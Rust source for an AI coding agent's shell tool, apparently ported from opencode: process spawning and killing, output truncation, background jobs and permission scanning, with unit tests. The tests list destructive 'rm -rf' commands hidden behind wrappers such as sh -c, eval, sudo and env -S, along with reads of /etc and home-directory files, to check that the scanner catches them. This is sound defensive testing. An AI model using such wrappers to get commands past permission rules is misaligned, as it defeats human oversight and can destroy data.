            #[cfg(unix)]
            {
                use std::os::unix::process::CommandExt;
                cmd.as_std_mut().process_group(0);
            }
            let mut child = cmd
                .spawn()
                .map_err(|err| ToolError::Failed(format!("Failed to spawn command: {err}")))?;
            let pid = child.id().unwrap_or(0);
            let group = crate::process_group::register(pid);

            let stdout = child.stdout.take();
            let stderr = child.stderr.take();
            let (chunk_tx, chunk_rx) = tokio::sync::mpsc::channel::<String>(64);
            spawn_reader(stdout, chunk_tx.clone());
            spawn_reader(stderr, chunk_tx.clone());
            drop(chunk_tx);

            let (exit_tx, exit_rx) = tokio::sync::oneshot::channel::<Option<i64>>();
            tokio::spawn(async move {
                let code = match child.wait().await {
                    Ok(status) => status.code().map(|code| code as i64),
                    Err(_) => None,
                };
                drop(group);
                let _ = exit_tx.send(code);
            });

            let kill: KillFn = {
                Arc::new(move |force_after: Duration| {
                    Box::pin(async move {
                        #[cfg(unix)]
                        {
                            let pgid = pid as libc::pid_t;
                            unsafe { libc::kill(-pgid, libc::SIGTERM) };
                            let deadline = tokio::time::Instant::now() + force_after;
                            // The group, not just the shell: what it
                            // started can outlast it.
                            while tokio::time::Instant::now() < deadline {
                                if !crate::process_group::is_alive(pid) {
                                    return;
                                }
                                tokio::time::sleep(Duration::from_millis(50)).await;
                            }
                            if crate::process_group::is_alive(pid) {
                                unsafe { libc::kill(-pgid, libc::SIGKILL) };
                            }
                        }
                        #[cfg(not(unix))]
                        {
                            // No graceful signal on Windows: force-kill the
                            // whole process tree right away.
                            let _ = force_after;
                            // shell_env: not routed. A fixed Windows system tool that kills a
                            // process tree by pid; nothing the agent or a config names.
                            let _ = std::process::Command::new("taskkill")
                                .args(["/PID", &pid.to_string(), "/T", "/F"])
                                .stdin(std::process::Stdio::null())
                                .stdout(std::process::Stdio::null())
                                .stderr(std::process::Stdio::null())
                                .status();
                        }
                    }) as BoxFuture<'static, ()>
                })
            };

            Ok(SpawnedProcess {
                pid,
                chunks: chunk_rx,
                exit: Box::pin(async move { exit_rx.await.unwrap_or(None) }),
                kill,
            })
        })
    }
}

// ---------------------------------------------------------------------------
// Run loop (shell.ts:428-644)
// ---------------------------------------------------------------------------

/// The bash tool parameters (TS `Parameters`, shell/prompt.ts:15-23).
#[derive(Debug, Clone, Deserialize)]
pub struct Parameters {
    pub command: String,
    pub timeout: Option<i64>,
    pub workdir: Option<String>,
    /// Run as a background shell ([`jobs`], alforria extension).
    #[serde(default)]
    pub background: bool,
}

#[derive(Debug)]
struct RunInput {
    shell: String,
    command: String,
    cwd: PathBuf,
    timeout: u64,
}

/// Told to the model when the command ended but something it started did not.
const LEFT_RUNNING: &str = "The command finished, but a background process it started is still running. Its further output is not captured, and the shells tool does not know it. Start such a process with `background: true` instead of `&` to be able to read its output and kill it.";

fn metadata_output(output: &str) -> MetadataInput {
    MetadataInput {
        title: None,
        metadata: Some(json!({ "output": output })),
    }
}

/// The run loop (shell.ts:428-595): rolling output window, per-chunk
/// metadata, spill file at the truncation limit, and the
/// exit/abort/timeout race.
async fn run(
    truncate: &Arc<dyn Truncate>,
    spawner: &Arc<dyn ShellSpawner>,
    input: RunInput,
    ctx: &ToolCtxRef<'_>,
) -> Result<ExecuteResult, ToolError> {
    let (max_lines, max_bytes) = truncate.limits().await;
    let keep = max_bytes * 2;

    let mut list: VecDeque<String> = VecDeque::new();
    let mut used = 0usize;
    let mut last = String::new();
    let mut full = String::new();
    let mut file: Option<PathBuf> = None;
    let mut sink: Option<tokio::fs::File> = None;
    let mut cut = false;
    let mut expired = false;
    let mut aborted = false;
    let mut left_running = false;

    ctx.metadata.metadata(metadata_output("")).await?;

    let spawned = spawner
        .spawn(ShellSpawn {
            shell: input.shell.clone(),
            command: input.command.clone(),
            cwd: input.cwd.clone(),
            // The write guard is there exactly for a session that is
            // restricted or that outside input started
            // (`SessionMark::OutsideStart`, `session::tools::resolve`).
            outside_run: ctx.instance.write_guard.is_some(),
        })
        .await?;
    let SpawnedProcess {
        pid: _,
        mut chunks,
        mut exit,
        kill,
    } = spawned;
    let mut chunks_open = true;

    let timeout = tokio::time::sleep(Duration::from_millis(input.timeout + 100));
    tokio::pin!(timeout);

    let code = loop {
        tokio::select! {
            chunk = async { chunks.recv().await }, if chunks_open => {
                match chunk {
                    Some(chunk) => {
                        used += chunk.len();
                        list.push_back(chunk.clone());
                        while used > keep && list.len() > 1 {
                            match list.pop_front() {
                                Some(item) => {
                                    used -= item.len();
                                    cut = true;
                                }
                                None => break,
                            }
                        }

                        let combined = format!("{last}{chunk}");
                        last = preview(&combined);

                        if file.is_some() {
                            if let Some(sink) = sink.as_mut() {
                                use tokio::io::AsyncWriteExt;
                                sink.write_all(chunk.as_bytes()).await.map_err(|err| {
                                    ToolError::Failed(format!("Failed to write output file: {err}"))
                                })?;
                            }
                        } else {
                            full.push_str(&chunk);
                            if full.len() > max_bytes {
                                let next = truncate.write(&full).await;
                                file = Some(next.clone());
                                cut = true;
                                let opened = tokio::fs::OpenOptions::new()
                                    .append(true)
                                    .open(&next)
                                    .await
                                    .map_err(|err| {
                                        ToolError::Failed(format!("Failed to open output file: {err}"))
                                    })?;
                                sink = Some(opened);
                                full.clear();
                                ctx.metadata.metadata(metadata_output(&last)).await?;
                            }
                        }
                        ctx.metadata.metadata(metadata_output(&last)).await?;
                    }
                    None => chunks_open = false,
                }
            }
            code = &mut exit => {
                // Keep draining — the exit status can win the race while
                // the reader tasks still hold a final read, so a one-shot
                // try_recv drain would drop trailing chunks. Bounded, and
                // still abortable: a background process may hold the pipe
                // open for as long as it lives.
                let drain = ExitDrain::start();
                loop {
                            let drained = tokio::select! {
                                biased;
                                _ = ctx.abort.cancelled() => {
                                    aborted = true;
                                    kill(FORCE_KILL_AFTER).await;
                                    break;
                                }
                                drained = drain.next(&mut chunks) => drained,
                            };
                            let chunk = match drained {
                                Drained::Chunk(chunk) => chunk,
                                Drained::Closed => break,
                                Drained::HeldOpen => {
                                    left_running = true;
                                    break;
                                }
                            };
                            used += chunk.len();
                            list.push_back(chunk.clone());
                            while used > keep && list.len() > 1 {
                                match list.pop_front() {
                                    Some(item) => {
                                        used -= item.len();
                                        cut = true;
                                    }
                                    None => break,
                                }
                            }
                            let combined = format!("{last}{chunk}");
                            last = preview(&combined);
                            if file.is_some() {
                                if let Some(sink) = sink.as_mut() {
                                    use tokio::io::AsyncWriteExt;
                                    sink.write_all(chunk.as_bytes()).await.map_err(|err| {
                                        ToolError::Failed(format!("Failed to write output file: {err}"))
                                    })?;
                                }
                            } else {
                                full.push_str(&chunk);
                                if full.len() > max_bytes {
                                    let next = truncate.write(&full).await;
                                    file = Some(next.clone());
                                    cut = true;
                                    let opened = tokio::fs::OpenOptions::new()
                                        .append(true)
                                        .open(&next)
                                        .await
                                        .map_err(|err| {
                                            ToolError::Failed(format!("Failed to open output file: {err}"))
                                        })?;
                                    sink = Some(opened);
                                    full.clear();
                                }
                            }
                        }
                break code;
            }
            _ = &mut timeout => {
                expired = true;
                kill(FORCE_KILL_AFTER).await;
                break None;
            }
            _ = ctx.abort.cancelled() => {
                aborted = true;
                kill(FORCE_KILL_AFTER).await;
                break None;
            }
        }
    };
    // Scoped exit of the chunk sink mirrors closeSink (shell.ts:450-473).
    // tokio::fs::File buffers small writes in its state machine and only
    // submits them to the OS on the next write or flush; dropping the
    // handle merely schedules an async close with no ordering guarantee
    // against a later reader of the spill file. Flush the pipe before
    // returning so the spill content is complete when the caller reads it.
    if let Some(mut sink) = sink.take() {
        use tokio::io::AsyncWriteExt;
        let _ = sink.flush().await;
        let _ = sink.sync_all().await;
    }

    let mut meta: Vec<String> = Vec::new();
    if expired {
        meta.push(format!(
            "shell tool terminated command after exceeding timeout {timeout} ms. If this command is expected to take longer and is not waiting for interactive input, retry with a larger timeout value in milliseconds.",
            timeout = input.timeout,
        ));
    }
    if aborted {
        meta.push("User aborted the command".to_string());
    }
    if left_running {
        meta.push(LEFT_RUNNING.to_string());
    }
    let raw: String = list.iter().map(|item| item.as_str()).collect();
    let (mut output, end_cut) = tail(&raw, max_lines, max_bytes);
    if end_cut {
        cut = true;
    }
    if file.is_none() && end_cut {
        file = Some(truncate.write(&raw).await);
    }

    if output.is_empty() {
        output = "(no output)".to_string();
    }

    if cut && file.is_some() {
        let file = file.as_deref().expect("checked").display();
        output = format!("...output truncated...\n\nFull output saved to: {file}\n\n{output}");
    }

    if !meta.is_empty() {
        output += &format!(
            "\n\n<shell_metadata>\n{}\n</shell_metadata>",
            meta.join("\n")
        );
    }

    // The model only sees `output`, not the `exit` metadata. Surface a
    // non-zero status so failures are not silently treated as success.
    match code {
        Some(0) => {}
        Some(code) => output.push_str(&format!("\n\n[exit code: {code}]")),
        None => output.push_str("\n\n[exit code: signal]"),
    }

    let metadata_output = if last.is_empty() {
        preview(&output)
    } else {
        last
    };
    let mut metadata = json!({
        "output": metadata_output,
        "exit": code,
        "truncated": cut,
    });
    if cut {
        if let Some(file) = &file {
            metadata["outputPath"] = json!(file.display().to_string());
        }
    }

    Ok(ExecuteResult {
        title: input.command.clone(),
        metadata,
        output,
        attachments: None,
    })
}

/// How long a background call waits for the command's first output, or for
/// it to fail, before it returns.
const BACKGROUND_STARTUP: Duration = Duration::from_secs(2);

/// Start `command` as a background shell and report how it started.
async fn run_background(
    truncate: &Arc<dyn Truncate>,
    spawner: &Arc<dyn ShellSpawner>,
    shell: String,
    command: String,
    cwd: PathBuf,
    observer: Option<jobs::Observer>,
    ctx: &ToolCtxRef<'_>,
) -> Result<ExecuteResult, ToolError> {
    let job = jobs::start(
        spawner,
        ctx.session_id,
        ShellSpawn {
            shell,
            command: command.clone(),
            cwd,
            outside_run: ctx.instance.write_guard.is_some(),
        },
        observer,
    )
    .await?;
    tokio::select! {
        _ = job.done() => {}
        _ = tokio::time::sleep(BACKGROUND_STARTUP) => {}
        _ = ctx.abort.cancelled() => {
            job.kill(true).await;
            return Err(ToolError::Aborted);
        }
    }
    let status = job.report();
    let printed = job.read().text;
    let (max_lines, max_bytes) = truncate.limits().await;
    let (mut output, cut) = tail(&printed, max_lines, max_bytes);
    if cut {
        output = format!("...output truncated...\n\n{output}");
    }
    let preview = preview(&output);
    if output.is_empty() {
        output = "(no output yet)".to_string();
    }
    let (id, label) = (&job.id, status.label());
    output += &if status.is_running() {
        format!("\n\n<shell_metadata>\nRunning in the background as {id}. Use the shells tool with this id to read its output, wait for it or kill it. You will be told if it ends by itself.\n</shell_metadata>")
    } else {
        format!("\n\n<shell_metadata>\nThe background command has already ended: {label}.\n</shell_metadata>")
    };
    Ok(ExecuteResult {
        title: command,
        metadata: json!({
            "output": preview,
            "exit": match status {
                jobs::Status::Exited(code) => code,
                _ => None,
            },
            "truncated": cut,
            "shellId": id,
        }),
        output,
        attachments: None,
    })
}

// ---------------------------------------------------------------------------
// Tool (shell.ts:338-645)
// ---------------------------------------------------------------------------

/// `Global.Path.tmp` — `path.join(os.tmpdir(), app)` (core/global.ts:15).
fn tmp_dir() -> PathBuf {
    std::env::temp_dir().join("opencode")
}

/// `flags.bashDefaultTimeoutMs ?? 2 * 60 * 1000` (shell.ts:347).
pub fn default_timeout_ms() -> u64 {
    2 * 60 * 1000
}

/// The bash tool: rendered prompt + run pipeline against the M4.1 seam.
pub struct ShellTool {
    /// The (already acceptable) shell, e.g. `"bash"` or `"/bin/zsh"`.
    pub shell: String,
    pub default_timeout_ms: u64,
    pub truncate: Arc<dyn Truncate>,
    pub spawner: Arc<dyn ShellSpawner>,
    /// Told when a background shell starts and ends.
    pub observer: Option<jobs::Observer>,
}

impl ShellTool {
    pub fn new(
        shell: impl Into<String>,
        default_timeout_ms: u64,
        truncate: Arc<dyn Truncate>,
        spawner: Arc<dyn ShellSpawner>,
    ) -> Self {
        ShellTool {
            shell: shell.into(),
            default_timeout_ms,
            truncate,
            spawner,
            observer: None,
        }
    }

    pub fn with_observer(mut self, observer: jobs::Observer) -> Self {
        self.observer = Some(observer);
        self
    }

    /// `ShellPrompt.render` (shell.ts:597-604) — rendered once per instance.
    pub async fn render(&self) -> anyhow::Result<prompt::RenderedPrompt> {
        let (max_lines, max_bytes) = self.truncate.limits().await;
        prompt::render(
            &shell_name(&self.shell),
            std::env::consts::OS,
            prompt::Limits {
                max_lines,
                max_bytes,
            },
            self.default_timeout_ms,
            &tmp_dir(),
        )
    }

    /// Build the registered `bash` tool definition.
    pub async fn def(&self, agents: Arc<dyn Agents>) -> ToolDef {
        let rendered = self.render().await.expect("complete prompt values");
        let shell = self.shell.clone();
        let default_timeout_ms = self.default_timeout_ms;
        let truncate = Arc::clone(&self.truncate);
        let spawner = Arc::clone(&self.spawner);
        let observer = self.observer.clone();
        define::<Parameters, _>(
            TOOL_ID,
            rendered.description,
            rendered.parameters,
            None,
            Arc::clone(&self.truncate),
            agents,
            move |params: Parameters, ctx: ToolCtxRef<'_>| {
                let (observer, shell, default_timeout_ms, truncate, spawner) = (
                    observer.clone(),
                    shell.clone(),
                    default_timeout_ms,
                    Arc::clone(&truncate),
                    Arc::clone(&spawner),
                );
                Box::pin(async move {
                    let name = shell_name(&shell);
                    let ps = is_ps(&shell);
                    let cwd = match &params.workdir {
                        Some(workdir) => resolve_path(&ctx.instance.directory, workdir),
                        None => ctx.instance.directory.clone(),
                    };
                    if let Some(timeout) = params.timeout {
                        if timeout < 0 {
                            return Err(ToolError::Failed(format!(
                                "Invalid timeout value: {timeout}. Timeout must be a positive number."
                            )));
                        }
                    }
                    let timeout =
                        u64::try_from(params.timeout.unwrap_or(default_timeout_ms as i64))
                            .unwrap_or(default_timeout_ms);

                    let parser = parse::parser_for(&name);
                    let nodes = parser
                        .parse(&params.command)
                        .map_err(|e| ToolError::Failed(e.to_string()))?;
                    let nodes = if ps || id::to_kind(&name) == "cmd" {
                        nodes
                    } else {
                        with_inner_commands(parser.as_ref(), nodes)?
                    };
                    let mut scan = collect(&nodes, &cwd, ps, &shell, ctx.instance).await;
                    let redirects = parser
                        .redirects(&params.command)
                        .map_err(|e| ToolError::Failed(e.to_string()))?;
                    collect_redirects(&mut scan, &redirects, &cwd, ps, &shell, ctx.instance).await;
                    if !contains_path(&cwd, ctx.instance) {
                        scan.push_dir(outside_target(&cwd).display().to_string());
                    }
                    ask(&ctx, &scan, &params.command).await?;

                    if params.background {
                        return run_background(
                            &truncate,
                            &spawner,
                            shell,
                            params.command,
                            cwd,
                            observer,
                            &ctx,
                        )
                        .await;
                    }
                    run(
                        &truncate,
                        &spawner,
                        RunInput {
                            shell: shell.clone(),
                            command: params.command.clone(),
                            cwd,
                            timeout,
                        },
                        &ctx,
                    )
                    .await
                }) as BoxFuture<'_, Result<ExecuteResult, ToolError>>
            },
        )
    }
}

#[cfg(test)]
mod tests {
    use std::sync::Mutex;

    use super::*;
    use crate::tool::def::{Ask, AskRequest, Extra, MetadataSink};
    use crate::tool::permission::Ruleset;
    use crate::tool::truncate::TruncateService;
    use crate::tool::truncate::MAX_BYTES as TRUNC_MAX_BYTES;
    use crate::tool::truncate::MAX_LINES as TRUNC_MAX_LINES;

    struct RecordingAsk {
        requests: Mutex<Vec<AskRequest>>,
    }

    impl RecordingAsk {
        fn new() -> Self {
            RecordingAsk {
                requests: Mutex::new(Vec::new()),
            }
        }
    }

    impl Ask for RecordingAsk {
        fn ask<'a>(&'a self, request: AskRequest) -> BoxFuture<'a, Result<(), ToolError>> {
            Box::pin(async move {
                self.requests.lock().unwrap().push(request);
                Ok(())
            })
        }
    }

    impl MetadataSink for RecordingAsk {
        fn metadata<'a>(&'a self, _input: MetadataInput) -> BoxFuture<'a, Result<(), ToolError>> {
            Box::pin(async move { Ok(()) })
        }
    }

    struct FixedAgents;

    impl Agents for FixedAgents {
        fn get<'a>(
            &'a self,
            _agent: &'a str,
        ) -> BoxFuture<'a, Result<crate::tool::def::AgentInfo, ToolError>> {
            Box::pin(async move {
                Ok(crate::tool::def::AgentInfo {
                    name: "build".to_string(),
                    description: None,
                    mode: crate::tool::def::AgentMode::Primary,
                    permission: Ruleset::new().into(),
                })
            })
        }

        fn list<'a>(&'a self) -> BoxFuture<'a, Vec<crate::tool::def::AgentInfo>> {
            Box::pin(async move { Vec::new() })
        }
    }

    fn temp(name: &str) -> PathBuf {
        let dir =
            std::env::temp_dir().join(format!("opencode-shell-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("create temp dir");
        dir
    }

    #[allow(dead_code)]
    fn ctx<'a>(
        ask: &'a RecordingAsk,
        instance: &'a InstanceContext,
        extra: &'a Extra,
    ) -> ToolCtxRef<'a> {
        ToolCtxRef {
            session_id: "ses_1",
            message_id: "msg_1",
            agent: "build",
            call_id: None,
            abort: tokio_util::sync::CancellationToken::new(),
            messages: &[],
            extra,
            instance,
            ask,
            metadata: ask,
        }
    }

    // ------------------------------------------------------------------
    // Helper helpers
    // ------------------------------------------------------------------

    #[test]
    fn unquote_strips_matching_pair() {
        assert_eq!(unquote("\"a b\""), "a b");
        assert_eq!(unquote("'a b'"), "a b");
        assert_eq!(unquote("\"a'"), "\"a'");
        assert_eq!(unquote("\""), "\"");
        assert_eq!(unquote(""), "");
    }

    #[test]
    fn glob_prefix_cuts_at_first_glob_char() {
        assert_eq!(glob_prefix("/tmp/fo*"), Some("/tmp/fo"));
        assert_eq!(glob_prefix("/tmp"), Some("/tmp"));
        assert_eq!(glob_prefix("*foo"), None);
        assert_eq!(glob_prefix("a[b"), Some("a"));
    }

    #[test]
    fn auto_var_requires_boundary() {
        // TS lookahead: $HOMEWORK must NOT expand HOME.
        let home = expand("$HOMEWORK", "/tmp", "bash");
        assert_eq!(home, "$HOMEWORK");
        // $HOME alone (end of input) and $HOME/ both expand.
        assert_eq!(
            expand("$HOME", "/tmp", "bash"),
            std::env::var("HOME").unwrap_or_default()
        );
        assert!(expand("$HOME/", "/tmp", "bash").ends_with('/'));
    }

    #[test]
    fn dynamic_detection() {
        assert!(dynamic("(Get-Date)", false));
        assert!(dynamic("@(Get-Date)", false));
        assert!(dynamic("$(x)", false));
        assert!(dynamic("${x}", false));
        assert!(dynamic("`x", false));
        assert!(dynamic("$x", false));
        assert!(!dynamic("plain", false));
        // PS: `$` without `env:` is dynamic, `$env:VAR` is not.
        assert!(!dynamic("$env:VAR", true));
        assert!(dynamic("$var", true));
    }

    #[test]
    fn provider_strips_filesystem_provider() {
        assert_eq!(provider("filesystem::/tmp"), Some("/tmp".to_string()));
        assert_eq!(provider("registry::/tmp"), None);
        assert_eq!(provider("c:/tmp"), Some("c:/tmp".to_string()));
        assert_eq!(provider("ab:/tmp"), None);
        assert_eq!(provider("/tmp"), Some("/tmp".to_string()));
    }

    #[test]
    fn path_args_filters_flags() {
        let parts = |texts: &[&str]| {
            texts
                .iter()
                .map(|t| Part {
                    kind: "word".to_string(),
                    text: t.to_string(),
                })
                .collect::<Vec<_>>()
        };
        assert_eq!(
            path_args(&parts(&["rm", "-rf", "/tmp"]), false, false),
            vec!["/tmp".to_string()]
        );
        assert_eq!(
            path_args(&parts(&["chmod", "+x", "file"]), false, false),
            vec!["file".to_string()]
        );
        assert_eq!(
            path_args(&parts(&["del", "/x", "a"]), false, true),
            vec!["a".to_string()]
        );
    }

    #[test]
    fn preview_caps_to_last_bytes() {
        let text = "a".repeat(31_000);
        let out = preview(&text);
        assert!(out.starts_with("...\n\n"));
        assert_eq!(out.len(), MAX_METADATA_LENGTH + 5);
    }

    #[test]
    fn tail_utf8_boundary() {
        // "é" is 2 bytes; force the byte budget to split it.
        let text = "éééé";
        let (out, cut) = tail(text, 100, 4);
        assert!(cut);
        // 4 bytes from the end lands mid-"é": the boundary scan must skip
        // the continuation byte and keep valid UTF-8.
        assert_eq!(out, "éé");
    }

    #[test]
    fn tail_keeps_last_lines() {
        let text = "a\nb\nc\nd";
        assert_eq!(tail(text, 10, 100), ("a\nb\nc\nd".to_string(), false));
        let (out, cut) = tail(text, 2, 100);
        assert!(cut);
        assert_eq!(out, "c\nd");
    }

    // ------------------------------------------------------------------
    // collect
    // ------------------------------------------------------------------

    #[cfg(unix)]
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn grep_patterns_do_not_request_external_directory_access() {
        let dir = temp("grep-patterns");
        let instance = InstanceContext {
            directory: dir.clone(),
            worktree: dir.clone(),
            write_guard: None,
        };
        for command in [
            r#"grep -R "/dev" -n poc docs/security tsconfig.json package.json || true"#,
            "grep -nRA2 /dev .",
            "grep -A 2 /dev .",
            "grep -m 1 /dev .",
            "grep -- /dev .",
            "grep -e /dev -e /etc .",
            r#"grep --regexp="/dev" --exclude-dir=/etc --include=/bin ."#,
            "grep --color=always --binary-files=text /dev .",
            "grep -R /dev . 2>/dev/null",
        ] {
            let scan = redirect_scan(command, &dir);
            assert!(scan.dirs.is_empty(), "{command}: {:?}", scan.dirs);
            let recorder = RecordingAsk::new();
            let extra = Extra::default();
            ask(&ctx(&recorder, &instance, &extra), &scan, command)
                .await
                .unwrap();
            let requests = recorder.requests.lock().unwrap();
            assert_eq!(requests.len(), 1, "{command}");
            assert_eq!(requests[0].permission, "bash", "{command}");
        }
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[cfg(unix)]
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn grep_files_pattern_files_and_redirections_still_need_permission() {
        let root = temp("grep-operands");
        let project = root.join("project");
        let outside = root.join("outside files");
        std::fs::create_dir_all(&project).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        let outside = outside.display().to_string();
        for command in [
            format!(r#"grep -R pattern "{outside}""#),
            format!(r#"grep -e /dev "{outside}/file""#),
            format!(r#"grep "{outside}/file" --regexp=/dev"#),
            format!(r#"grep -f "{outside}/patterns" ."#),
            format!(r#"grep --file="{outside}/patterns" ."#),
            format!(r#"grep -Rnf"{outside}/patterns" ."#),
            format!(r#"grep -- /dev "{outside}/file""#),
            format!(r#"grep -e /dev -- -f "{outside}/file""#),
            format!(r#"/usr/bin/grep /dev "{outside}/file""#),
            format!(r#"'grep' /dev "{outside}/file""#),
            format!(r#"grep /dev . > "{outside}/output""#),
            format!(r#"grep /dev . < "{outside}/input""#),
            // The shell joins the continued line into `-e`.
            format!("grep \"{outside}/file\" -\\\ne root"),
        ] {
            let scan = redirect_scan(&command, &project);
            assert_eq!(scan.dirs, [outside.as_str()], "{command}");
        }
        // These expressions are omitted from the parser's flat parts, or
        // can expand to several operands. Do not guess which one is a pattern.
        for command in [
            format!(r#"grep $pattern "{outside}/file""#),
            format!(r#"grep "$(printf pattern)" "{outside}/file""#),
            format!(r#"grep <(printf pattern) "{outside}/file""#),
            format!(r#"grep {{one,two}} "{outside}/file""#),
            format!(r#"grep * "{outside}/file""#),
            format!(r#"grep --unknown-option "{outside}/file""#),
        ] {
            let scan = redirect_scan(&command, &project);
            assert!(scan.dirs.contains(&outside), "{command}: {:?}", scan.dirs);
        }
        std::fs::remove_dir_all(root).unwrap();
    }

    #[cfg(unix)]
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn grep_posix_operands_after_the_pattern_still_need_permission() {
        let root = temp("grep-posix-operands");
        let project = root.join("project");
        let outside = root.join("outside files");
        std::fs::create_dir_all(&project).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        let outside = outside.display().to_string();
        for command in [
            format!(r#"POSIXLY_CORRECT=1 grep pattern -e "{outside}/file""#),
            format!(r#"POSIXLY_CORRECT=1 grep pattern --regexp "{outside}/file""#),
            format!(r#"POSIXLY_CORRECT=1 grep pattern -A "{outside}/file""#),
            format!(r#"export POSIXLY_CORRECT=1; grep pattern -e "{outside}/file""#),
        ] {
            let scan = redirect_scan(&command, &project);
            assert!(scan.dirs.contains(&outside), "{command}: {:?}", scan.dirs);
        }
        std::fs::remove_dir_all(root).unwrap();
    }

    #[cfg(unix)]
    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn grep_dev_directory_operands_still_need_permission() {
        let dir = temp("grep-dev-operands");
        for command in [
            "grep -R pattern /dev",
            "grep -e /dev /dev",
            "grep -- -e /dev",
        ] {
            let scan = redirect_scan(command, &dir);
            assert_eq!(scan.dirs, ["/dev"], "{command}");
        }
        std::fs::remove_dir_all(dir).unwrap();
    }

    fn scan_sync(command: &str, directory: &Path, worktree: &Path) -> Scan {
        let parser = parse::parser_for("bash");
        let nodes = with_inner_commands(parser.as_ref(), parser.parse(command).expect("parse"))
            .expect("unwrap");
        let cwd = directory.to_path_buf();
        let instance = InstanceContext {
            directory: directory.to_path_buf(),
            worktree: worktree.to_path_buf(),
            write_guard: None,
        };
        tokio::task::block_in_place(|| {
            tokio::runtime::Handle::current()
                .block_on(collect(&nodes, &cwd, false, "bash", &instance))
        })
    }

    #[cfg(unix)]
    #[tokio::test(flavor = "multi_thread")]
    async fn collect_sees_paths_the_file_list_missed() {
        let dir = temp("collect-escapes");
        let home = dirs::home_dir().unwrap();
        let home_glob = home.display().to_string();
        let root_home = user_home("root").display().to_string();
        let cases: &[(&str, &str)] = &[
            // Not in the file-command list.
            ("head /etc/hostname", "/etc"),
            ("tar -C /etc -cf out.tar .", "/etc"),
            // Environment and home expansion.
            ("cat $HOME/.profile", &home_glob),
            ("cat ${HOME}/.profile", &home_glob),
            // Wherever this system keeps root's home (`/var/root` on macOS).
            ("cat ~root/.profile", &root_home),
            // `--opt=path`.
            ("cp --target-directory=/etc payload", "/etc"),
            // `cd` moves where later arguments resolve.
            ("cd /etc && cat hostname", "/etc"),
        ];
        for (command, expected) in cases {
            let scan = scan_sync(command, &dir, &dir);
            assert!(
                scan.dirs.iter().any(|d| d == expected),
                "{command}: {:?}",
                scan.dirs
            );
        }
        // Not paths out of the project, or not real ones.
        for command in [
            "grep -r /api/v1 .",
            "curl https://example.com/etc/passwd",
            "sed s/a/b/ file.txt",
            "git log origin/main",
            "cat src/../file.txt",
        ] {
            let scan = scan_sync(command, &dir, &dir);
            assert!(scan.dirs.is_empty(), "{command}: {:?}", scan.dirs);
        }
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn bash_rules_see_the_command_behind_its_disguises() {
        let dir = temp("collect-disguises");
        for command in [
            "X=1 rm -rf build",
            "/bin/rm -rf build",
            "\\rm -rf build",
            "\"rm\" -rf build",
            "sh -c 'rm -rf build'",
            "bash -lc \"rm -rf build\"",
            "eval 'rm -rf build'",
            "env FOO=1 rm -rf build",
            "sudo -n rm -rf build",
            "command rm -rf build",
            "nohup rm -rf build",
            "timeout 5 rm -rf build",
            "echo a | xargs rm -rf build",
            "find . -name x -exec rm -rf build ;",
            "sudo env X=1 sh -c 'rm -rf build'",
            // A flag's value is not the command.
            "sudo -u root rm -rf build",
            "env -u HOME rm -rf build",
            "echo a | xargs -n 1 -I {} rm -rf build",
            "timeout -s KILL 5s rm -rf build",
            "nice -n 10 rm -rf build",
            "sudo -nu root rm -rf build",
            "env -S \"rm -rf build\"",
            "env --split-string=\"rm -rf build\"",
            "env -S\"rm -rf build\"",
            "env -Srm -rf build",
            "env -iSrm -rf build",
            "env -iiiiiiiiiiiiiiiiiiiiiiiiSrm -rf build",
            // Past any number of flags and settings.
            "env -i A=1 B=2 C=3 D=4 E=5 F=6 G=7 H=8 I=9 J=10 K=11 L=12 M=13 rm -rf build",
        ] {
            let scan = scan_sync(command, &dir, &dir);
            assert!(
                scan.patterns.iter().any(|p| p == "rm -rf build"),
                "{command}: {:?}",
                scan.patterns
            );
            assert!(scan.always.iter().any(|p| p == "rm *"), "{command}");
        }
        // Too long to unwrap is refused, not waved through.
        let parser = parse::parser_for("bash");
        let long = format!("env {} rm -rf build", "A=1 ".repeat(80));
        assert!(with_inner_commands(parser.as_ref(), parser.parse(&long).unwrap()).is_err());
        let long = format!("env rm -rf '{}'", "x".repeat(9000));
        assert!(with_inner_commands(parser.as_ref(), parser.parse(&long).unwrap()).is_err());
        let long = format!("env -{}Srm -rf build", "i".repeat(300));
        assert!(with_inner_commands(parser.as_ref(), parser.parse(&long).unwrap()).is_err());
        // A plain command is asked about once, as before.
        let scan = scan_sync("rm -rf build", &dir, &dir);
        assert_eq!(scan.patterns, vec!["rm -rf build".to_string()]);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn collect_cd_only_command_has_no_patterns() {
        let dir = temp("collect-cd");
        let scan = scan_sync("cd /tmp", &dir, &dir);
        assert!(scan.patterns.is_empty(), "{scan:?}");
        assert!(scan.always.is_empty());
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn collect_pattern_and_arity_always() {
        let dir = temp("collect-pattern");
        let scan = scan_sync("git commit -m \"a b c\"", &dir, &dir);
        assert_eq!(scan.patterns, vec!["git commit -m \"a b c\"".to_string()]);
        assert_eq!(scan.always, vec!["git commit *".to_string()]);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn collect_files_command_yields_external_dirs() {
        let dir = temp("collect-files");
        let scan = scan_sync("rm -rf /somewhere/else", &dir, &dir);
        assert!(scan.dirs.contains(&"/somewhere".to_string()), "{scan:?}");
        assert_eq!(scan.patterns, vec!["rm -rf /somewhere/else".to_string()]);
        assert_eq!(scan.always, vec!["rm *".to_string()]);
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn collect_files_command_inside_instance_skips_dir() {
        let dir = temp("collect-inside");
        std::fs::write(dir.join("file.txt"), "x").expect("write");
        let scan = scan_sync("rm file.txt", &dir, &dir);
        assert!(scan.dirs.is_empty(), "{scan:?}");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn collect_glob_prefix_cuts_before_scan() {
